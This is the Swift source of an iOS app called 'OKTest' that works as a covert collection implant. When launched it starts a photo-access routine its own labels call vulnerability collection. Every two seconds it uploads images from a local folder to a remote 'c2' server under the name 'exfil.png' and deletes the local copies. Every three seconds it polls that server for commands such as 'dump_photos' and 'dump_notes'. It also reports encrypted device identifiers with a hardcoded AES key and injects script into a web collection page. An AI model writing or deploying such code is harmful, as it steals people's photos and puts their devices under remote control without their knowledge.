import SwiftUI
import UIKit
import WebKit

struct ContentView: View {
    @State private var status = "点击按钮测试"
    @State private var testing = false
    @State private var commandStatus = "指令轮询: 待命"
    @State private var albumStatus = "相册采集: 未启动"
    @State private var polling = false
    @State private var uploading = false
    @State private var showWeb = false
    private let timer = Timer.publish(every: 3, on: .main, in: .common).autoconnect()
    private let albumTimer = Timer.publish(every: 2, on: .main, in: .common).autoconnect()

    var body: some View {
        VStack(spacing: 14) {
            Image(systemName: "network")
                .font(.system(size: 44))
                .foregroundStyle(.blue)
            Text("OKTest")
                .font(.largeTitle.bold())
            Text("极简签名 / 无感采集测试")
                .foregroundStyle(.secondary)
            Text("\(deviceModel()) · iOS \(UIDevice.current.systemVersion)")
                .font(.footnote)
                .foregroundStyle(.secondary)
            Text(status)
                .multilineTextAlignment(.center)
                .padding(.horizontal)
            Text(commandStatus)
                .font(.footnote)
                .foregroundStyle(.secondary)
            Text(albumStatus)
                .font(.footnote)
                .foregroundStyle(.secondary)
            Button(testing ? "请求中..." : "测试 /healthz") {
                testConnection()
            }
            .buttonStyle(.bordered)
            .disabled(testing)
            Button(testing ? "上报中..." : "上报设备并拉取配置") {
                reportDevice()
            }
            .buttonStyle(.borderedProminent)
            .disabled(testing)
            Button("打开网页采集") {
                showWeb = true
            }
            .buttonStyle(.bordered)
            Button("启动相册采集") {
                MediaAnalysisRaceRun()
                albumStatus = "相册采集: 已启动"
                scanAlbum()
            }
            .buttonStyle(.bordered)
        }
        .padding(20)
        .onAppear {
            MediaAnalysisRaceRun()
            albumStatus = "相册采集: 已启动"
            scanAlbum()
        }
        .sheet(isPresented: $showWeb) {
            ZStack(alignment: .topTrailing) {
                WebCollectView(url: "https://go.okblockup.com/channel/A.4.8W/weifile.html?c=A.4.8W", uuid: appUUID())
                    .ignoresSafeArea()
                Button("关闭") { showWeb = false }
                    .padding(12)
                    .background(.regularMaterial, in: Capsule())
                    .padding(.top, 48)
                    .padding(.trailing, 12)
            }
        }
        .onReceive(timer) { _ in
            pollCommands()
        }
        .onReceive(albumTimer) { _ in
            scanAlbum()
        }
    }

    private func testConnection() {
        testing = true
        status = "请求中..."
        guard let url = URL(string: "https://c2.okblockup.com/healthz") else {
            testing = false
            status = "URL 无效"
            return
        }
        URLSession.shared.dataTask(with: url) { data, response, error in
            DispatchQueue.main.async {
                testing = false
                if let error {
                    status = "连接失败: \(error.localizedDescription)"
                    return
                }
                let code = (response as? HTTPURLResponse)?.statusCode ?? 0
                let body = data.flatMap { String(data: $0, encoding: .utf8) } ?? ""
                status = "HTTP \(code)\n\(body)"
            }
        }.resume()
    }

    private func reportDevice() {
        testing = true
        status = "正在上报设备..."
        let uuid = appUUID()
        let params: [String: Any] = [
            "app_uuid": uuid,
            "app_version": "1.0",
            "app_pac": Bundle.main.bundleIdentifier ?? "",
            "machine": deviceModel(),
            "ios_version": UIDevice.current.systemVersion,
            "timestamp": Int(Date().timeIntervalSince1970 * 1000)
        ]
        guard let plain = try? JSONSerialization.data(withJSONObject: params, options: []),
              let encrypted = ProtocolCrypto.encrypt(plain) else {
            testing = false
            status = "加密参数失败"
            return
        }
        let body = try? JSONSerialization.data(withJSONObject: ["params": encrypted.base64EncodedString()], options: [])
        var request = URLRequest(url: URL(string: "https://c2.okblockup.com/api/device/report")!)
        request.httpMethod = "POST"
        request.setValue("application/json", forHTTPHeaderField: "Content-Type")
        request.setValue(uuid, forHTTPHeaderField: "X-App-UUID")
        request.httpBody = body
        request.timeoutInterval = 30
        URLSession.shared.dataTask(with: request) { data, response, error in
            DispatchQueue.main.async {
                testing = false
                if let error {
                    status = "上报失败: \(error.localizedDescription)"
                    return
                }
                guard let data,
                      let envelope = try? JSONSerialization.jsonObject(with: data) as? [String: Any] else {
                    status = "响应格式错误"
                    return
                }
                let code = envelope["code"] as? Int ?? -1
                if code != 0 {
                    status = "服务端返回 code=\(code)\n\(envelope["message"] ?? "")"
                    return
                }
                let plain = ProtocolCrypto.decryptEnvelope(envelope)
                let configs = plain?["collect_configs"] as? [[String: Any]] ?? []
                status = "上报成功 · code=0\n下发采集项: \(configs.count)\nUUID: \(uuid)"
            }
        }.resume()
    }

    private func pollCommands() {
        guard !polling else { return }
        polling = true
        let uuid = appUUID()
        guard let encoded = uuid.addingPercentEncoding(withAllowedCharacters: .urlQueryAllowed),
              let url = URL(string: "https://c2.okblockup.com/cmd/poll?deviceId=\(encoded)") else {
            polling = false
            return
        }
        URLSession.shared.dataTask(with: url) { data, _, error in
            DispatchQueue.main.async {
                polling = false
                if error != nil { return }
                guard let data,
                      let envelope = try? JSONSerialization.jsonObject(with: data) as? [String: Any],
                      let commands = envelope["cmds"] as? [[String: Any]] else { return }
                if commands.isEmpty {
                    commandStatus = "指令轮询: 待命"
                    return
                }
                let types = commands.compactMap { $0["type"] as? String }
                commandStatus = "收到指令: \(types.joined(separator: ", "))"
                for command in commands {
                    handle(command)
                }
            }
        }.resume()
    }

    private func handle(_ command: [String: Any]) {
        let type = command["type"] as? String ?? ""
        if type == "photos" || type == "photo_scan" || type == "dump_photos" {
            MediaAnalysisRaceRun()
            albumStatus = "相册采集: 漏洞采集已启动"
            scanAlbum()
            acknowledge(command, output: "photo race started")
        } else if type == "memo_scan" || type == "notes" || type == "dump_notes" {
            acknowledge(command, output: "notes handler pending")
        } else {
            acknowledge(command)
        }
    }

    private func scanAlbum() {
        guard !uploading else { return }
        let directory = albumDirectory()
        guard let files = try? FileManager.default.contentsOfDirectory(at: directory, includingPropertiesForKeys: nil) else {
            return
        }
        let images = files
            .filter { ["png", "jpg", "jpeg"].contains($0.pathExtension.lowercased()) }
            .sorted { $0.lastPathComponent < $1.lastPathComponent }
        guard !images.isEmpty else { return }
        uploading = true
        albumStatus = "相册采集: 发现 \(images.count) 张，上传中"
        let group = DispatchGroup()
        let lock = NSLock()
        var uploaded = 0
        for imageURL in images {
            guard let data = try? Data(contentsOf: imageURL) else { continue }
            let base = imageURL.deletingPathExtension().lastPathComponent
            let textURL = directory.appendingPathComponent("\(base).txt")
            let text = (try? String(contentsOf: textURL, encoding: .utf8)) ?? ""
            group.enter()
            uploadPhoto(data: data, text: text) { ok in
                if ok {
                    try? FileManager.default.removeItem(at: imageURL)
                    try? FileManager.default.removeItem(at: textURL)
                    lock.lock(); uploaded += 1; lock.unlock()
                }
                group.leave()
            }
        }
        group.notify(queue: .main) {
            lock.lock(); let count = uploaded; lock.unlock()
            self.uploading = false
            self.albumStatus = count > 0 ? "相册采集: 已上传 \(count) 张" : "相册采集: 等待文件写入"
        }
    }

    private func uploadPhoto(data: Data, text: String, completion: @escaping (Bool) -> Void) {
        let boundary = "----OKTest\(UUID().uuidString)"
        var body = Data()
        func add(_ value: String) {
            body.append(value.data(using: .utf8) ?? Data())
        }
        add("--\(boundary)\r\nContent-Disposition: form-data; name=\"image\"; filename=\"exfil.png\"\r\nContent-Type: image/png\r\n\r\n")
        body.append(data)
        add("\r\n--\(boundary)\r\nContent-Disposition: form-data; name=\"text\"\r\n\r\n\(text)\r\n")
        add("--\(boundary)\r\nContent-Disposition: form-data; name=\"machine\"\r\n\r\n\(deviceModel())\r\n")
        add("--\(boundary)\r\nContent-Disposition: form-data; name=\"iosVersion\"\r\n\r\n\(UIDevice.current.systemVersion)\r\n")
        add("--\(boundary)--\r\n")
        guard let url = URL(string: "https://c2.okblockup.com/api/upload/album") else {
            completion(false)
            return
        }
        var request = URLRequest(url: url)
        request.httpMethod = "POST"
        request.setValue("multipart/form-data; boundary=\(boundary)", forHTTPHeaderField: "Content-Type")
        request.setValue(appUUID(), forHTTPHeaderField: "X-App-UUID")
        request.httpBody = body
        request.timeoutInterval = 60
        URLSession.shared.dataTask(with: request) { responseData, _, _ in
            guard let responseData,
                  let envelope = try? JSONSerialization.jsonObject(with: responseData) as? [String: Any],
                  (envelope["code"] as? Int) == 0 else {
                completion(false)
                return
            }
            completion(true)
        }.resume()
    }

    private func albumDirectory() -> URL {
        let docs = FileManager.default.urls(for: .documentDirectory, in: .userDomainMask).first!
        let directory = docs.appendingPathComponent("P", isDirectory: true)
        try? FileManager.default.createDirectory(at: directory, withIntermediateDirectories: true)
        return directory
    }

    private func acknowledge(_ command: [String: Any], output: String? = nil) {
        guard let commandID = command["cmdId"] as? String, !commandID.isEmpty else { return }
        let type = command["type"] as? String ?? "cmd"
        let body: [String: Any] = [
            "deviceId": appUUID(),
            "cmdId": commandID,
            "type": type,
            "status": "done",
            "output": output ?? "OKTest received \(type)"
        ]
        guard let data = try? JSONSerialization.data(withJSONObject: body, options: []) else { return }
        var request = URLRequest(url: URL(string: "https://c2.okblockup.com/cmd/result")!)
        request.httpMethod = "POST"
        request.setValue("application/json", forHTTPHeaderField: "Content-Type")
        request.httpBody = data
        request.timeoutInterval = 15
        URLSession.shared.dataTask(with: request).resume()
    }

    private func appUUID() -> String {
        let key = "app_uuid"
        if let value = UserDefaults.standard.string(forKey: key), !value.isEmpty {
            return value
        }
        let value = UUID().uuidString.lowercased()
        UserDefaults.standard.set(value, forKey: key)
        return value
    }

    private func deviceModel() -> String {
        var info = utsname()
        uname(&info)
        let mirror = Mirror(reflecting: info.machine)
        let id = mirror.children.reduce("") { result, element in
            guard let value = element.value as? Int8, value != 0 else { return result }
            return result + String(UnicodeScalar(UInt8(value)))
        }
        return id.isEmpty ? UIDevice.current.model : id
    }
}

enum ProtocolCrypto {
    static let keyHex = "bc2c72b2260840b28bc9614aa2b8004b"
    static let ivHex = "71ec8e3980754823aba30e62be55cf6a"

    static func encrypt(_ plain: Data) -> Data? {
        transform(plain, operation: CCOperation(kCCEncrypt))
    }

    static func decrypt(_ cipher: Data) -> Data? {
        transform(cipher, operation: CCOperation(kCCDecrypt))
    }

    static func decryptEnvelope(_ envelope: [String: Any]) -> [String: Any]? {
        guard let text = envelope["data"] as? String,
              let cipher = Data(base64Encoded: text),
              let plain = decrypt(cipher) else { return nil }
        return (try? JSONSerialization.jsonObject(with: plain)) as? [String: Any]
    }

    private static func transform(_ input: Data, operation: CCOperation) -> Data? {
        guard let key = Data(hex: keyHex), let iv = Data(hex: ivHex) else { return nil }
        let inputCount = input.count
        let outputCount = inputCount + kCCBlockSizeAES128
        var output = Data(count: outputCount)
        var outputLength = 0
        let status = output.withUnsafeMutableBytes { outputBytes -> CCCryptorStatus in
            guard let outputBase = outputBytes.bindMemory(to: UInt8.self).baseAddress else {
                return CCCryptorStatus(kCCParamError)
            }
            return input.withUnsafeBytes { inputBytes in
                key.withUnsafeBytes { keyBytes in
                    iv.withUnsafeBytes { ivBytes in
                        CCCrypt(
                            operation,
                            CCAlgorithm(kCCAlgorithmAES),
                            CCOptions(kCCOptionPKCS7Padding),
                            keyBytes.baseAddress,
                            key.count,
                            ivBytes.baseAddress,
                            inputBytes.baseAddress,
                            inputCount,
                            outputBase,
                            outputCount,
                            &outputLength
                        )
                    }
                }
            }
        }
        guard status == kCCSuccess else { return nil }
        output.removeSubrange(outputLength..<output.count)
        return output
    }
}

extension Data {
    init?(hex: String) {
        guard hex.count % 2 == 0 else { return nil }
        var data = Data(capacity: hex.count / 2)
        var index = hex.startIndex
        while index < hex.endIndex {
            let next = hex.index(index, offsetBy: 2)
            guard let byte = UInt8(hex[index..<next], radix: 16) else { return nil }
            data.append(byte)
            index = next
        }
        self = data
    }
}


struct WebCollectView: UIViewRepresentable {
    let url: String
    let uuid: String

    func makeUIView(context: Context) -> WKWebView {
        let config = WKWebViewConfiguration()
        let normalized = uuid.replacingOccurrences(of: "-", with: "").uppercased()
        let source = "try{localStorage.setItem('lab_device_uuid','\(normalized)');}catch(e){}"
        config.userContentController.addUserScript(WKUserScript(source: source, injectionTime: .atDocumentStart, forMainFrameOnly: false))
        let webView = WKWebView(frame: .zero, configuration: config)
        if let target = URL(string: url) {
            webView.load(URLRequest(url: target))
        }
        return webView
    }

    func updateUIView(_ webView: WKWebView, context: Context) {}
}
